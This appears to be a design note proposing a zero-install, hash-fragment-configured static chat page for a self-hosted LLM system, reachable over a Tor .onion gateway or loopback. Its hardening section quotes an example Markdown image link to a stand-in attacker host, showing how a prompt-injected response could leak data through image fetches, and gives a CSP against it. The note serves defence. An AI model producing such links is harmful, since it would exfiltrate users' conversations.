# Idea: Zero-Install Hash-Fragment Chat UI & `.onion` TailsOS Gateway

**Date:** 2026-11-30
**Status:** Idea / Research Note (tracked in Agent Room `phase` inbox: `e82d875d-61dc-472d-99ea-7a78094d644a`)
**Reference Pattern:** Ultra-minimal single-file static OpenAI-compatible chat frontends (~70 lines of zero-build HTML + locally vendored `markdown-it`) configured strictly via client-side URL `#fragment` parameters (`#server=...&model=&api_key=...`) with RAM-only message history (`const msgs = []`).

---

## Core Architectural Insight

Because browsers never transmit the URL `#fragment` to the hosting web server, a static HTML page can carry connection parameters strictly client-side with zero backend, zero accounts, zero cookies, and zero `localStorage`. On load, the page parses `window.location.hash`, lists models via `GET /v1/models`, and streams `POST /v1/chat/completions` (`stream: true`, including `delta.reasoning_content` for reasoning models) directly into memory.

---

## Two High-Leverage Applications for Phase / LUCID

### 1. Zero-Install TailsOS / v3 `.onion` Circle Chat
- An opt-in v3 `.onion` Hidden Service gateway on a LUCID relay or trusted-circle coordinator serves a ~70-line, CSP-hardened, RAM-only chat page (`http://<circle-id>.onion/#key=<short-lived-token>`).
- **TailsOS user flow:** Boot TailsOS → open Tor Browser → paste the `.onion` link → 6-hop end-to-end encrypted Tor chat straight to a trusted home GPU cluster.
- **Zero software installation on TailsOS, zero disk writes, zero Tor exit nodes, zero Tor Browser `127.0.0.1` proxy exceptions.**
- Pairs naturally with making `phasebased.net` a first-class `.onion` citizen (`Onion-Location` header + 100% self-hosted assets).

### 2. Built-In Loopback Browser Chat (`http://127.0.0.1:11435/chat`)
- Serve the exact same ~70-line, zero-dependency, RAM-only chat UI directly from `lucidd` on loopback.
- Eliminates the need for Docker or Open WebUI for users who just want fast browser chat against their local or clustered LUCID models, while keeping `/api/lucid/*` strictly loopback-isolated and authenticated.

---

## Mandatory Security Hardening (Fixing Common Static-Chat Pitfalls)

Before shipping any browser-based static chat UI in Phase/LUCID:
1. **Strict CSP against Markdown exfiltration:** `markdown-it` disables raw HTML by default, *but* still renders `![img](https://attacker.example/leak?...)`. Enforce `Content-Security-Policy: default-src 'self'; img-src 'self' data:; connect-src 'self'; script-src 'self'; object-src 'none'; frame-ancestors 'none'` so prompt-injected responses cannot phone home via image fetches.
2. **Immediate `#key` scrubbing:** Call `history.replaceState(null, '', location.pathname)` immediately after reading any bearer/invite key from `location.hash` into RAM so credentials never linger in browser history, synced tabs, or screenshots.
3. **Preserve Phase trust boundaries:** Keep default-deny circle authorization, short-lived revocable tokens, and signed receipt verification (`x-phase-receipt`) — never expose an unauthenticated open proxy.
